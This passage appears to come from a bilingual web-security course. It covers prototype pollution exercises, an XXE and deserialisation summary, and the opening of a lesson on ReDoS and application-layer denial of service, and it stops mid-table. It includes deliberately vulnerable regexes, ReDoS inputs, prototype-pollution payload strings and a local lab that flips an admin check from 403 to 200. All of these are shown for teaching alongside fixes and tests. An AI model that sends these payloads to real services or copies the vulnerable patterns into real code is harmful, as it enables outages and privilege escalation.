  <li><strong>Vá một lỗ Prototype Pollution dạng đường dẫn dấu chấm (dot-path):</strong> mở tệp <code>chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs</code>, tìm đúng dòng <code>// TODO (Bai tap Thuc hanh)</code> ngay trên hàm <code>setByPathSafe(target, dotPath, value)</code>. Hiện tại gọi <code>setByPathSafe({}, "__proto__.polluted", true)</code> hoặc <code>setByPathSafe({}, "constructor.prototype.polluted", true)</code> vẫn làm bẩn <code>Object.prototype</code>! <em>Gợi ý 3 bước viết hàm:</em> (1) tách <code>dotPath</code> theo dấu <code>'.'</code>, từ chối đoạn rỗng, và kiểm <strong>mọi</strong> đoạn (kể cả đoạn cuối cùng!) với <code>FORBIDDEN_KEYS</code> rồi ném lỗi <code>ERR_PROTOTYPE_POLLUTION_BLOCKED</code>; (2) duyệt các đoạn trung gian bằng <code>Object.hasOwn(cur, part)</code> và tạo tầng còn thiếu bằng <code>Object.create(null)</code> thay cho <code>{}</code>; (3) chỉ gán <code>cur[parts[parts.length - 1]] = value</code> sau khi mọi đoạn đã vượt qua kiểm tra.</li>
  <li><strong>Thêm Test #9 vào bộ test hồi quy:</strong> mở tệp <code>chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code>, import thêm <code>setByPathSafe</code> từ <code>./03-prototype-pollution-va-va-loi.mjs</code>, rồi viết Test #9 với 3 khẳng định: (a) <code>setByPathSafe(Object.create(null), "ui.theme", "dark")</code> ghi đúng <code>"dark"</code> với nút trung gian nguyên mẫu <code>null</code>; (b) cả <code>"__proto__.isAdmin"</code> lẫn <code>"constructor.prototype.role"</code> đều ném lỗi khớp <code>/ERR_PROTOTYPE_POLLUTION_BLOCKED/</code>; (c) giữ nguyên <code>({}).isAdmin === undefined</code> và <code>({}).role === undefined</code>. <em>(Nếu bị kẹt, bạn có thể đối chiếu đáp án mẫu đã kiểm chạy trong tệp ghi chú <code>out/sec-6-3-xml-deser.ghichu.md</code>.)</em></li>
  <li><strong>Thực hành bắn <code>curl</code> vào lab HTTP cục bộ:</strong> chạy <code>node chay/sec-6-3-xml-deser/05-lab-http-cuc-bo.mjs</code> (trên <code>127.0.0.1:18563</code>) và chạy lần lượt các bước 1–4 của chuỗi lệnh <code>curl</code> ở Mục 5B để thấy tận mắt <code>/api/admin-check</code> lật từ <code>403</code> sang <code>200</code> trên <code>/vuln/profile-prefs</code>, đứng vững ở <code>403</code> trên <code>/safe/profile-prefs</code>, dọn sạch bằng <code>/reset-prototype</code> và trả <code>400</code> ở <code>/safe/import-xml</code>. Nhấn <code>Ctrl+C</code> tắt server khi làm xong.</li>
</ol>
<p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code> in ra <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code> (sau khi bạn thêm Test #9), và bạn đã thấy tận mắt cả <code>400 BLOCKED</code> ở <code>/safe/import-xml</code> lẫn <code>403 DENIED</code> giữ nguyên ở <code>/safe/profile-prefs</code> trên lab cục bộ.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">XXE — XML External Entity (Thực thể ngoài XML)</span><span class="v">Lỗ hổng (CWE-611) xảy ra khi bộ phân tích XML tự mở đường dẫn URI ngoài (<code>file://</code>, <code>http://</code>) do kẻ xấu khai báo, làm lộ tệp cục bộ hoặc kích hoạt SSRF.</span></div>
  <div class="kv"><span class="k">DTD — Document Type Definition (Định nghĩa kiểu tài liệu)</span><span class="v">Phần đầu <code>&lt;!DOCTYPE ...&gt;</code> của tài liệu XML dùng khai báo cấu trúc và macro thực thể; tắt hẳn DTD sẽ chặn trọn cả XXE lẫn XML Bomb.</span></div>
  <div class="kv"><span class="k">Billion Laughs / XML Bomb (Bom XML)</span><span class="v">Tấn công từ chối dịch vụ (CWE-776) dùng các thực thể nội bộ lồng nhau để một payload nhỏ xíu phình to theo cấp số nhân làm tràn RAM.</span></div>
  <div class="kv"><span class="k">Insecure Deserialisation (Giải tuần tự hoá không an toàn)</span><span class="v">Lỗ hổng (CWE-502) khi dựng lại đối tượng sống từ byte hoặc văn bản có nhãn kiểu không đáng tin, cho phép kẻ xấu khởi tạo class nguy hiểm hoặc chạy mã tuỳ ý.</span></div>
  <div class="kv"><span class="k">Gadget / Gadget Chain (Linh kiện / Chuỗi linh kiện)</span><span class="v">Các class hoặc nhánh code có sẵn trong ứng dụng/thư viện mà kẻ tấn công kích hoạt qua giải tuần tự hoá hoặc Prototype Pollution để leo thang thành RCE.</span></div>
  <div class="kv"><span class="k">Prototype Pollution (Ô nhiễm nguyên mẫu)</span><span class="v">Lỗ hổng JavaScript (CWE-1321) khi dữ liệu ngoài sửa bản mẫu chung <code>Object.prototype</code> qua khoá <code>__proto__</code> hoặc <code>constructor.prototype</code>, ảnh hưởng toàn bộ tiến trình.</span></div>
  <div class="kv"><span class="k">Object.create(null) (Đối tượng nguyên mẫu rỗng)</span><span class="v">Tạo một object kiểu từ điển có nguyên mẫu bằng <code>null</code> nên không kế thừa gì từ <code>Object.prototype</code> và không thể bị leo ngược qua <code>__proto__</code>.</span></div>
  <div class="kv"><span class="k">SafeConstructor / JSON_SCHEMA (Lược đồ phân tích YAML an toàn)</span><span class="v">Chế độ parser YAML giới hạn (trên Java SnakeYAML và Node.js <code>js-yaml</code>) chỉ chấp nhận dữ liệu thụ động và từ chối mọi thẻ chạy hàm hoặc tạo class.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li><strong>Dữ liệu phải mãi là dữ liệu:</strong> XXE (<code>CWE-611</code>), YAML/giải tuần tự hoá nguy hiểm (<code>CWE-502</code>) và Prototype Pollution (<code>CWE-1321</code>) đều chung một sai lầm gốc — để dữ liệu từ ngoài đổi hành vi bộ phân tích, tạo đối tượng sống hoặc sửa bản mẫu chung của runtime.</li>
  <li><strong>Diệt XXE và bom XML ngay từ cấu hình parser:</strong> tắt hoàn toàn DTD và thực thể ngoài trên các parser XML đầy đủ (<code>disallow-doctype-decl=true</code> bên Java, <code>noent: false</code>/<code>dtdload: false</code> bên <code>libxmljs</code>, <code>defusedxml</code> bên Python); với <code>fast-xml-parser</code> (vốn không nạp thực thể ngoài), đặt <code>processEntities: false</code> để tránh bom thực thể và giữ thư viện luôn mới; bật thêm IMDSv2 làm phòng thủ chiều sâu trên cloud; và luôn nhớ các tệp <code>.svg</code>, <code>.docx</code>, <code>.xlsx</code> đều chứa XML bên trong.</li>
  <li><strong>Không bao giờ giải tuần tự hoá định dạng thực thi từ nguồn lạ:</strong> ưu tiên <code>JSON.parse()</code> kèm lược đồ chặt thay cho Java <code>ObjectInputStream</code>, Jackson <code>enableDefaultTyping()</code>, <code>pickle</code>, PHP <code>unserialize()</code> hay bộ đọc YAML cũ; ký xác thực HMAC-SHA256 nếu phải gửi trạng thái vòng qua client.</li>
  <li><strong><code>JSON.parse()</code> an toàn trước thẻ RCE nhưng KHÔNG tự chống Prototype Pollution:</strong> nó vẫn giữ nguyên khoá <code>"__proto__"</code> và <code>"constructor"</code>; đưa kết quả vào hàm gộp sâu hay hàm gán đường dẫn viết ẩu sẽ làm bẩn <code>Object.prototype</code> khắp cả server Node.js.</li>
  <li><strong>Phòng thủ Prototype Pollution nhiều lớp:</strong> xác thực <code>req.body</code> bằng lược đồ chặt Zod/Ajv thay vì merge sâu object lạ; chặn đủ cả ba khoá (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>); dùng <code>Object.hasOwn()</code>; dùng <code>Map</code> hoặc <code>Object.create(null)</code> cho từ điển động; và thử nghiệm cờ <code>--disable-proto=throw</code>.</li>
  <li><strong>Khoá mọi ranh giới parser bằng test hồi quy:</strong> giữ bộ test tự động <code>node:test</code> chạy trong CI để sau này có đổi thư viện hay refactor hàm tiện ích cũng không bao giờ vô tình mở lại XXE, YAML độc hay Prototype Pollution.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP XML External Entity (XXE) Prevention Cheat Sheet</span><span class="lc-sub">Cấu hình mẫu chép dùng ngay để tắt DTD và thực thể ngoài trên Java (DOM, SAX, StAX, JAXB), Node.js, Python và .NET.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Deserialization Cheat Sheet</span><span class="lc-sub">Hướng dẫn theo từng ngôn ngữ để thay thế bộ giải tuần tự hoá nguy hiểm, cấu hình Java ObjectInputFilter và dùng YAML/JSON an toàn.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/xxe" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — XXE Injection</span><span class="lc-sub">Chuỗi lab tương tác miễn phí luyện XXE đọc tệp, XXE-to-SSRF, Blind OOB XXE và XXE ẩn trong tệp tải lên SVG/DOCX.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/prototype-pollution" target="_blank" rel="noopener">
  <span class="lc-ico">☣️</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Prototype Pollution</span><span class="lc-sub">Bài giảng trực quan kèm lab miễn phí cho cả Prototype Pollution phía trình duyệt (DOM XSS) lẫn leo thang trên máy chủ Node.js.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/611.html" target="_blank" rel="noopener">
  <span class="lc-ico">📋</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-611 — Improper Restriction of XML External Entity Reference</span><span class="lc-sub">Đặc tả chính thức của CWE-611, các mã CVE thực tế và hệ thống phân loại biện pháp khắc phục lỗ hổng XXE.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/1321.html" target="_blank" rel="noopener">
  <span class="lc-ico">📋</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-1321 — Prototype Pollution</span><span class="lc-sub">Tài liệu chuẩn CWE mô tả cơ chế sửa trái phép thuộc tính nguyên mẫu đối tượng, mẫu tấn công JavaScript và cách phòng thủ.</span></span>
</a>
<a class="link-card" href="/courses/nodejs">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Node.js</span><span class="lc-sub">Ôn lại mô hình đối tượng JavaScript, luồng dữ liệu, middleware Express và các cờ runtime Node.js đứng sau các bản demo của bài này.</span></span>
</a>
<a class="link-card" href="/courses/spring-boot">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Spring Boot</span><span class="lc-sub">Đi sâu hơn vào cơ chế ánh xạ DTO bằng Jackson ObjectMapper, cấu hình SnakeYAML và kiến trúc backend Java doanh nghiệp.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.4 — Denial of service in your own code|||6.4 — Tự gây từ chối dịch vụ trong code của mình",
      slug: "sec-6-4-redos",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc cách một request vài chục byte có thể làm đóng băng hoặc nổ RAM máy chủ từ chính code của bạn: ReDoS (CWE-1333), payload khổng lồ, JSON lồng sâu (CWE-400), bom giải nén gzip (CWE-409), phân trang không trần (OWASP API4:2023) và thiếu timeout; chứng kiến trực tiếp Event Loop đóng băng trên Node.js, vá chuẩn đa tầng trên Node.js/Nginx lẫn Spring Boot và khoá bằng 8 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.4 · Application-layer Denial of Service</span>
<h2>Denial of service in your own code — ReDoS, giant payloads, and size limits</h2>
<p class="lead">Most students imagine a Denial of Service (DoS) attack as a huge botnet of 100,000 hacked machines flooding a data centre with gigabits of junk traffic. That is <em>network/volumetric DDoS</em>, and edge services like Cloudflare exist to absorb it (see <a href="/courses/ddos-protection">DDoS Protection &amp; Traffic Defense</a>). This lesson is about a far sneakier, far cheaper threat that Cloudflare <strong>cannot</strong> always save you from: <strong>application-layer DoS sitting inside your own code</strong> — where <strong>one single laptop</strong> sending <strong>one single 30-byte HTTP request</strong> (or a 5 KB compressed body, or <code>?limit=999999</code>) freezes 100% of your server's CPU or blows up your RAM in seconds. You will dissect <strong>ReDoS</strong> (<strong>CWE-1333</strong>), <strong>oversized payloads &amp; deeply nested JSON</strong> (<strong>CWE-400</strong>, <strong>CWE-770</strong>), <strong>decompression bombs</strong> (<strong>CWE-409</strong>), and <strong>unbounded pagination / missing timeouts</strong> (<strong>OWASP API4:2023</strong>; mapped in <strong>OWASP Top 10:2025</strong> to <strong>A06:2025 Insecure Design</strong>, <strong>A10:2025 Mishandling of Exceptional Conditions</strong>, and <strong>A02:2025 Security Misconfiguration</strong>). You will watch V8 freeze a live Node.js Event Loop with your own eyes, trigger and stop a 1,000x gzip bomb, harden both Node.js/Nginx and Spring Boot, and lock every boundary down with eight automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every ReDoS input, gzip decompression bomb, deep JSON payload, and local HTTP lab in this lesson runs strictly inside local Node.js scripts or against <code>127.0.0.1</code> on your own computer. Never send ReDoS probes, oversized bodies, gzip bombs, or unbounded queries to your university portal, a classmate's VPS, or any live production API without explicit written authorisation — even a single accidental ReDoS request can take a real production service offline for every user.</div>

<h3>1. Shooting yourself in the foot: why one 30-byte request can knock out your server (from zero)</h3>
<p>Start with an everyday picture. Imagine you open a busy coffee shop with <strong>one single super-fast cashier</strong> (this is the <strong>Node.js Event Loop</strong> — one JavaScript execution thread serving hundreds or thousands of concurrent users by handling each quick task in microseconds and moving to the next). As long as every customer asks for a normal latte, the line flies forward.</p>
<p>Now suppose a troublemaker walks up with a <strong>tiny piece of paper</strong> — only 30 characters long — containing a trick riddle whose rules force the cashier to check millions of combinations before saying "no". The cashier freezes behind the counter, staring at that one slip of paper for 60 seconds. Behind them, <strong>99 normal customers</strong> cannot order, cannot pay, and eventually walk out with a timeout error. The troublemaker did not need an army; they only needed one poorly designed rule inside your shop.</p>
<p>And what if another troublemaker skips riddles altogether and backs a <strong>dump truck</strong> through your front door (a 50 MB JSON body), or hands your cashier a <strong>tiny vacuum-sealed cube</strong> that explodes into a mountain of foam the moment you snip the plastic (a <strong>gzip decompression bomb</strong>)? Your shop runs out of floor space (RAM) and collapses — <strong>Out of Memory (OOM)</strong> — even though only one person walked in!</p>

<p>Security engineers call this <strong>Asymmetric DoS (Application-Layer Resource Exhaustion)</strong>: the attacker spends pennies of bandwidth and CPU on one ordinary laptop, while your server spends <strong>thousands or millions of times more CPU or RAM</strong> processing the request. Notice that switching to a multi-threaded backend like <strong>Java / Spring Boot</strong> does not magically immunise you either: Spring Boot's embedded Tomcat defaults to <code>200</code> worker threads, so just 200 tiny ReDoS requests (a few kilobytes total!) pin all 200 threads to 100% CPU and freeze the entire JVM.</p>

<p><strong>Where do students and junior engineers accidentally plant these time bombs in SWP391 projects, OJT internships, and first production VPS deployments?</strong></p>
<ul>
  <li><strong>Copy-pasting "clever" regexes from forums:</strong> grabbing an email, URL, or Markdown validation regex with nested quantifiers like <code>([a-zA-Z0-9]+)+</code> without checking how it behaves on a <em>non-matching</em> string.</li>
  <li><strong>Raising global body limits "to make an error go away":</strong> hitting <code>413 Payload Too Large</code> when one feature uploads a Base64 avatar, then hastily writing <code>app.use(express.json({ limit: '50mb' }))</code> for the <em>entire</em> API!</li>
  <li><strong>Forgetting pagination ceilings:</strong> writing <code>prisma.booking.findMany({ take: Number(req.query.limit) || 20 })</code> and letting anyone pass <code>?limit=1000000</code>.</li>
  <li><strong>Ignoring compression &amp; nesting:</strong> trusting a tiny <code>Content-Length</code> header on a <code>Content-Encoding: gzip</code> body, or running recursive validators over arbitrary user JSON.</li>
</ul>

<div class="note-ct"><strong>Lesson from a real student production project:</strong> on 14/11/2026, while reproducing upload flows on a local MinIO lab (no production exploit was observed), a real student production backend found that when an oversized file was uploaded directly via a presigned R2 URL and rejected at <code>/files/upload/presign-r2/complete</code>, the oversized object still remained in the storage bucket permanently. The fix updated <code>complete</code> to delete oversized objects (in addition to verifying key ownership). That real bug teaches a crucial principle of this lesson: <strong>a size check that happens too late — or rejects without stopping and cleaning up resource consumption — still lets an attacker exhaust your RAM, disk, or cloud storage quota.</strong></div>

<p>Keep this five-family map in front of you as we dissect and patch each pattern:</p>
<table>
  <thead>
    <tr>
      <th>Self-inflicted DoS family</th>
      <th>Trigger input</th>
      <th>What breaks on the server</th>
      <th>CWE &amp; OWASP mapping</th>
      <th>Primary defense</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>ReDoS (Catastrophic Backtracking)</strong></td>
      <td>25–40 char string failing at the last character</td>
      <td>100% CPU, Node.js Event Loop frozen for every user</td>
      <td><code>CWE-1333</code> · <code>A06:2025</code> / <code>A10:2025</code></td>
      <td>Length cap BEFORE regex + linear-time regex (or RE2 engine)</td>
    </tr>
    <tr>
      <td><strong>Oversized HTTP Payload</strong></td>
      <td>50 MB JSON/form body or endless chunked stream</td>
      <td>V8 heap OOM crash, network &amp; parser saturation</td>
      <td><code>CWE-400</code>, <code>CWE-770</code> · <code>A02:2025</code> / <code>API4:2023</code></td>
      <td>Strict per-route byte cap counted on the stream + Nginx <code>client_max_body_size</code></td>
    </tr>
    <tr>
      <td><strong>Decompression Bomb (Gzip / Zip)</strong></td>
      <td>~5 KB <code>Content-Encoding: gzip</code> body expanding 1,000x+</td>
      <td>Instant RAM spike from tiny request</td>
      <td><code>CWE-409</code> · <code>A10:2025</code> / <code>API4:2023</code></td>
      <td>Stream gunzip with hard cap on <em>decompressed</em> bytes + early <code>destroy()</code></td>
    </tr>
    <tr>
      <td><strong>Deeply Nested JSON</strong></td>
      <td>~72 KB payload nested 12,000 levels deep</td>
      <td><code>RangeError: Maximum call stack size exceeded</code></td>
      <td><code>CWE-400</code> · <code>A10:2025</code></td>
      <td>Iterative depth guard (e.g. max depth 20) with explicit stack</td>
    </tr>
    <tr>
      <td><strong>Unbounded Pagination, O(n^2) &amp; Slowloris</strong></td>
      <td><code>?limit=999999</code>, huge batch arrays, trickle TCP headers</td>
      <td>DB/RAM exhaustion, CPU spikes, socket starvation</td>
      <td><code>CWE-770</code> · <code>A06:2025</code> / <code>API4:2023</code></td>
      <td>Clamp <code>limit</code> &amp; batch sizes, use <code>Set</code>/<code>Map</code>, enforce HTTP timeouts</td>
    </tr>
  </tbody>
</table>

<h3>2. ReDoS (Regular Expression Denial of Service) — the backtracking maze that freezes the Event Loop</h3>
<p>To understand <strong>ReDoS (CWE-1333)</strong> from zero, you need to know how regular expressions actually execute under the hood in JavaScript (V8), Java (<code>java.util.regex</code>), Python (<code>re</code>), and PHP (PCRE). All four use a <strong>backtracking NFA (Non-deterministic Finite Automaton)</strong> engine. In plain terms, <em>backtracking NFA</em> simply means: whenever a pattern has multiple ways to match, the engine picks one branch, moves forward, and if it hits a dead end, it <strong>backs up and tries the next branch</strong> one path at a time. Not every regex engine works this way: <strong>linear-time engines</strong> such as Go's <code>regexp</code>, Rust's <code>regex</code>, and Google's <strong>RE2</strong> track all active matching states simultaneously in a single <code>O(n)</code> pass, so they never backtrack explosively.</p>
<p>Think of a backtracking engine like a hiker exploring a maze with chalk. Whenever a regex offers <em>more than one way</em> to split or match the same characters, the engine guesses the first path and walks forward. If the string matches cleanly to the end, the hiker exits instantly — which is why <strong>normal unit tests with valid inputs NEVER catch ReDoS!</strong></p>
<p>The disaster strikes when the string fails on the <strong>very last character</strong> (for example, 26 letters <code>a</code> followed by <code>!</code>). Instead of giving up immediately, the hiker backs up to the last fork and tries <em>every single alternative way</em> to partition those 26 letters into groups before finally admitting no match exists.</p>

<p>Consider the seemingly harmless pattern <code>/^([a-zA-Z0-9]+)+$/</code>:</p>
<ul>
  <li>Look closely at the <strong>nested quantifiers</strong>: an inner <code>+</code> ("one or more letters") wrapped inside an outer <code>+</code> ("repeat that group one or more times").</li>
  <li>For a string of length <code>n</code> made of <code>'a'</code> followed by <code>'!'</code>, how many ways can you chop <code>n</code> identical letters into non-empty chunks? At every gap between two adjacent letters, you can either "keep them in the same chunk" or "start a new chunk". With <code>n - 1</code> gaps, that is <strong>2^(n - 1)</strong> distinct paths!</li>
  <li>Every time an attacker adds just <strong>+1 character</strong>, the work <strong>doubles</strong>. Add <strong>+2 characters</strong>, and the runtime multiplies by <strong>4x</strong>!</li>
</ul>

<p>Trace how <code>/^([a-zA-Z0-9]+)+$/</code> branches on just <strong>3 letters</strong> (<code>"aaa!"</code>, where <code>n = 3</code> → <code>2^(3-1) = 4</code> partitions):</p>
<table>
  <thead>
    <tr>
      <th>Attempt #</th>
      <th>How the NFA splits <code>"aaa"</code></th>
      <th>Hits <code>!</code> before <code>$</code></th>
      <th>Next action</th>
    </tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><code>("aaa")</code> — 1 group of 3</td><td>Mismatch at <code>!</code></td><td>Backtrack to split <code>"aaa"</code> differently</td></tr>
    <tr><td>2</td><td><code>("aa")("a")</code> — groups of 2 + 1</td><td>Mismatch at <code>!</code></td><td>Backtrack again</td></tr>
    <tr><td>3</td><td><code>("a")("aa")</code> — groups of 1 + 2</td><td>Mismatch at <code>!</code></td><td>Backtrack again</td></tr>
    <tr><td>4</td><td><code>("a")("a")("a")</code> — three groups of 1</td><td>Mismatch at <code>!</code></td><td>No branches left → return <code>false</code></td></tr>
  </tbody>
</table>
<p>With <code>n = 3</code> it tries <code>2^2 = 4</code> partitions; with <code>n = 26</code> (<code>"aaaa...a!"</code>), it tries <strong><code>2^25 = 33,554,432</code></strong> partitions before finally returning <code>false</code>!</p>

<p>Two classic patterns create an <strong>Evil Regex</strong>:</p>
<ol>
  <li><strong>Nested quantifiers (exponential <code>O(2^n)</code>):</strong> <code>(a+)+$</code>, <code>([a-zA-Z0-9]+)+$</code>, <code>(&#92;w+&#92;s?)+$</code>, <code>(a*)*$</code>. Just 30–35 characters can stall a CPU core for minutes.</li>
  <li><strong>Overlapping alternations or adjacent ambiguous wildcards (exponential <code>O(2^n)</code> or polynomial <code>O(n^2)</code>):</strong> <code>(a|aa)+$</code>, <code>(a|a?)+$</code>, or <code>^.*.*=$</code> (two greedy <code>.*</code> competing over the same text — the same family of ambiguity that triggered the famous Cloudflare WAF outage in 2019!).</li>
</ol>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Tiny evil input arrives</span><span class="lz-d">Attacker sends a 27-character username <code>"aaaaaaaaaaaaaaaaaaaaaaaaaa!"</code> inside an ordinary JSON login or registration request.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">NFA hits dead end at "!"</span><span class="lz-d">The regex <code>/^([a-zA-Z0-9]+)+$/</code> consumes all 26 <code>a</code> characters, then fails when it reaches <code>!</code> before <code>$</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Exponential backtracking</span><span class="lz-d">V8 rewinds and tries millions of alternate groupings of the 26 letters, burning 100% of one CPU core synchronously.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Event Loop freezes</span><span class="lz-d">Because JavaScript runs on one thread, every other user's HTTP requests, WebSockets, and timers stall until the regex finishes.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-4-redos-a1.webp" alt="Comparison of ReDoS catastrophic backtracking blocking a single-threaded Event Loop versus linear-time validation: on the left, one tiny malicious payload traps the single worker in an exponentially branching maze and freezes every waiting user behind it; on the right, a length cap and linear pattern reject the bad input instantly so legitimate traffic keeps moving."></p>
<p><em>Above:</em> why ReDoS is uniquely lethal in Node.js (see <a href="/courses/nodejs">Node.js</a>). Because every request shares one Event Loop thread, one 30-byte backtracking regex locks the door on the entire queue of innocent users behind it.</p>

<p><strong>Watch V8 freeze your Event Loop live.</strong> Before running Demo 1, note two small JavaScript APIs used in the script:</p>
<ul>
  <li><code>performance.now()</code> (from <code>node:perf_hooks</code>): returns a high-resolution monotonic timestamp in milliseconds (far more accurate for measuring microsecond/millisecond CPU spikes than <code>Date.now()</code>).</li>
  <li><strong>Measuring Event Loop Lag:</strong> if you schedule <code>setTimeout(cb, 10)</code> right before running a synchronous function, a healthy Event Loop runs <code>cb</code> right around 10 ms later (lag ≈ 0–2 ms). If synchronous CPU work blocks the Event Loop for 250 ms, <code>cb</code> cannot fire until 250 ms later — so <code>lag ≈ 240 ms</code> directly measures how long every other user was frozen!</li>
</ul>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-6-4-redos/01-redos-dong-bang-event-loop.mjs</span>
<span class="tok-comment">// [VULN 1] Nested quantifiers: O(2^n) exponential backtracking</span>
export const VULN_USERNAME_RE = /^([a-zA-Z0-9]+)+$/;

<span class="tok-comment">// [VULN 2] Adjacent greedy wildcards: O(n^2) polynomial backtracking</span>
export const VULN_ASSIGN_RE = /^.*.*=$/;

<span class="tok-comment">// [SAFE] Linear-time regex + hard length cap BEFORE regex ever executes</span>
export const MAX_USERNAME_LEN = 64;
export const SAFE_USERNAME_RE = /^[a-zA-Z0-9]{3,64}$/;

export function validateUsernameSafe(input) {
  if (typeof input !== 'string') {
    return { ok: false, reason: 'ERR_TYPE: username must be a string' };
  }
  if (input.length &gt; MAX_USERNAME_LEN) {
    return { ok: false, reason: &#96;ERR_TOO_LONG: length &#36;{input.length} exceeds max &#36;{MAX_USERNAME_LEN}&#96; };
  }
  if (!SAFE_USERNAME_RE.test(input)) {
    return { ok: false, reason: 'ERR_FORMAT: only 3-64 ASCII letters/digits allowed' };
  }
  return { ok: true, value: input };
}</code></pre>

<div class="out">=== PHASE A: VULNERABLE REGEX (EXPONENTIAL BACKTRACKING O(2^n)) ===
Pattern: /^([a-zA-Z0-9]+)+$/  |  Evil input: "a".repeat(n) + "!"

  n=16 (17 chars) -&gt; match=false | time=0.47 ms
  n=18 (19 chars) -&gt; match=false | time=1.71 ms
  n=20 (21 chars) -&gt; match=false | time=6.92 ms
  n=22 (23 chars) -&gt; match=false | time=27.64 ms
  n=24 (25 chars) -&gt; match=false | time=115.59 ms
  n=26 (27 chars) -&gt; match=false | time=453.84 ms

=== PHASE B: EVENT LOOP FREEZE PROOF (10ms timer during 1 evil request) ===
  [UNSAFE] 1 evil input (n=25, 26 chars): regex=251.01 ms | 10ms timer delayed by lag=241.34 ms
  [SAFE]   same input   (n=25, 26 chars): regex=0.06 ms | 10ms timer delayed by lag=2.18 ms

=== PHASE C: POLYNOMIAL ReDoS O(n^2) (Pattern: /^.*.*=$/) ===
  n=2000 -&gt; match=false | time=6.37 ms
  n=4000 -&gt; match=false | time=25.40 ms
  n=8000 -&gt; match=false | time=104.43 ms

=== PHASE D: HARDENED VALIDATOR (LENGTH CAP + LINEAR REGEX) ===
  [normal_user] ok=true | time=0.056 ms | value=cuong2026
  [evil_26    ] ok=false | time=0.003 ms | ERR_FORMAT: only 3-64 ASCII letters/digits allowed
  [evil_50000 ] ok=false | time=0.002 ms | ERR_TOO_LONG: length 50001 exceeds max 64</div>

<p>Pause and read those numbers carefully:</p>
<ul>
  <li><strong>Phase A (<code>O(2^n)</code>):</strong> every time we added just <strong>+2 characters</strong>, the runtime jumped by roughly <strong>4x</strong>: <code>0.47 ms -&gt; 1.71 ms -&gt; 6.92 ms -&gt; 27.64 ms -&gt; 115.59 ms -&gt; 453.84 ms</code>! At <code>n=34</code> (a mere 35-character username), <code>453 ms * 4^4</code> is already <strong>nearly 2 minutes of total freeze</strong> from one single request.</li>
  <li><strong>Phase B (Event Loop Lag):</strong> a harmless <code>10 ms</code> timer scheduled right beside one 26-character evil input got delayed by <strong>241.34 ms</strong> — every other user's API call on that Node.js process stood completely frozen during that window. With the hardened validator, the exact same 26-character input finished in <code>0.06 ms</code> and the timer fired normally.</li>
  <li><strong>Phase C (<code>O(n^2)</code> Polynomial ReDoS):</strong> doubling length from <code>2000 -&gt; 4000 -&gt; 8000</code> quadrupled runtime (<code>6.37 ms -&gt; 25.40 ms -&gt; 104.43 ms</code>). What if an attacker sends a 100,000-character comment without a length limit? That single polynomial regex burns over <strong>15 seconds</strong> of CPU!</li>
  <li><strong>Phase D (Defense):</strong> checking <code>input.length &gt; 64</code> <em>before</em> invoking the regex rejected a 50,001-character attack in <strong>0.002 ms</strong>, and flattening <code>([a-zA-Z0-9]+)+</code> into <code>^[a-zA-Z0-9]{3,64}$</code> eliminated backtracking completely (<code>0.003 ms</code>).</li>
</ul>

<p><strong>How to rewrite a vulnerable regex (Before → After):</strong> the core rule is to remove ambiguity so every character can only belong to <em>one</em> sub-pattern — flatten nested quantifiers, make delimiters mandatory between repeated tokens, and replace competing wildcards with negated character classes:</p>
<table>
  <thead>
    <tr>
      <th>Vulnerable pattern (Before)</th>
      <th>Why it backtracks</th>
      <th>Linear rewrite (After)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>^([a-zA-Z0-9]+)+$</code></td>
      <td>Nested <code>+</code> inside <code>+</code> gives <code>2^(n-1)</code> ways to split letters</td>
      <td><code>^[a-zA-Z0-9]{3,64}$</code> (or <code>^[a-zA-Z0-9]+$</code>) — one flat quantifier</td>
    </tr>
    <tr>
      <td><code>^(&#92;w+&#92;s?)+$</code></td>
      <td>Optional <code>&#92;s?</code> lets adjacent <code>&#92;w+</code> groups merge and split exponentially</td>
      <td><code>^&#92;w+(?:&#92;s&#92;w+)*$</code> — mandatory space separates each word cleanly</td>
    </tr>
    <tr>
      <td><code>^.*.*=$</code></td>
